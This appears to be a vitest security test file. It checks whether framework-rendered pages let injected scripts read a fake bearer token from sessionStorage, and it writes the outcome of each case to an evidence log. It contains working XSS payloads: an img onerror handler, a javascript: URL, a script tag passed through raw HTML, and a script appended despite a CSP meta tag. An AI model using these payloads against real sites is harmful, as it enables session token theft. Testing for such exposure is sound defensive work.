// Whatever the framework escapes, a script that runs on the origin reads the token.
// The token decision (ticket #39): an opaque value in sessionStorage, sent as Bearer.
import { afterAll, beforeAll, describe, expect, it } from 'vitest'
import { FAKE_TOKEN, TOKEN_KEY } from '../src/hostile'
import { mounts } from './mounts'
import { fireError, win } from './probe'
import { line, start } from './evidence'

const F = 'token.txt'
// __pwned marks "the payload ran" for fireError(); __stolen is what it read.
const steal = `window.__pwned=1;window.__stolen=sessionStorage.getItem('${TOKEN_KEY}')`
const tick = (ms = 30) => new Promise((r) => setTimeout(r, ms))

beforeAll(() => {
  start(F, `TOKEN READ from sessionStorage['${TOKEN_KEY}'] by script on the origin, jsdom\n` +
    `token stored by the test: ${FAKE_TOKEN} (fake)\npayload run by the page: ${steal}\n`)
})
afterAll(() => line(F, '\nEnd of token.txt'))

const stolen = () => win().__stolen

describe.each(Object.keys(mounts))('%s', (fw) => {
  it('any script on the origin reads the token', async () => {
    const w = win()
    const results: Record<string, unknown> = {}
    const reset = () => { w.__stolen = undefined }
    const mountWith = (props: { name: string; link: string }) => {
      const target = document.createElement('div')
      document.body.appendChild(target)
      const dispose = mounts[fw](target, props)
      return { target, done: () => { dispose(); target.remove() } }
    }
    sessionStorage.setItem(TOKEN_KEY, FAKE_TOKEN)
    const img = `<img src=x onerror="${steal.replace(/"/g, '&quot;')}">`

    // a. the payload through the default text interpolation: no element is created
    reset(); let m = mountWith({ name: img, link: 'https://example.com' })
    m.target.querySelectorAll('.text img').forEach((i) => i.dispatchEvent(new w.Event('error')))
    await tick(); results['a. payload through text interpolation'] = stolen() ?? 'nothing read'
    m.done()

    // b. the payload through the raw-HTML escape hatch
    reset(); m = mountWith({ name: img, link: 'https://example.com' })
    const fired = await fireError(m.target.querySelectorAll('.html img'))
    results['b. payload through the raw-HTML hatch (<img onerror>)'] = stolen() ?? 'nothing read'
    if (fired.how.includes('jsdom had not compiled')) results['b. note'] = 'jsdom needed the handler attribute re-set before it would run it (see probe.ts)'
    m.done()

    // c. a javascript: URL in a bound href, clicked
    reset(); m = mountWith({ name: 'x', link: `javascript:${steal}` })
    ;(m.target.querySelector('.url') as HTMLAnchorElement).click()
    await tick(); results['c. javascript: URL in bound href, clicked'] = stolen() ?? 'nothing read'
    m.done()

    // d. a <script> element handed to the raw-HTML hatch
    reset(); m = mountWith({ name: `<script>${steal}</script>`, link: 'https://example.com' })
    await tick(); results['d. <script> element through the raw-HTML hatch'] = stolen() ?? 'nothing read'
    m.done()

    // e. a script element created by code that is already on the origin (a compromised
    //    dependency in our own bundle), with the framework mounted and a CSP meta present
    reset(); m = mountWith({ name: 'x', link: 'https://example.com' })
    const meta = document.createElement('meta')
    meta.httpEquiv = 'Content-Security-Policy'
    meta.content = "default-src 'none'; script-src 'none'"
    document.head.appendChild(meta)
    const s = document.createElement('script')
    s.textContent = steal
    document.head.appendChild(s)
    await tick(); results["e. script appended by origin code, CSP meta \"script-src 'none'\" in <head>"] = stolen() ?? 'nothing read'
    meta.remove(); s.remove(); m.done()

    line(F, `=== ${fw} ===`)
    for (const [k, v] of Object.entries(results)) line(F, `  ${k}: ${v}`)
    line(F)

    expect(results['a. payload through text interpolation']).toBe('nothing read')
    expect(results['b. payload through the raw-HTML hatch (<img onerror>)']).toBe(FAKE_TOKEN)
    expect(results['c. javascript: URL in bound href, clicked']).toBe(FAKE_TOKEN)
    expect(results['e. script appended by origin code, CSP meta "script-src \'none\'" in <head>']).toBe(FAKE_TOKEN)
  })
})
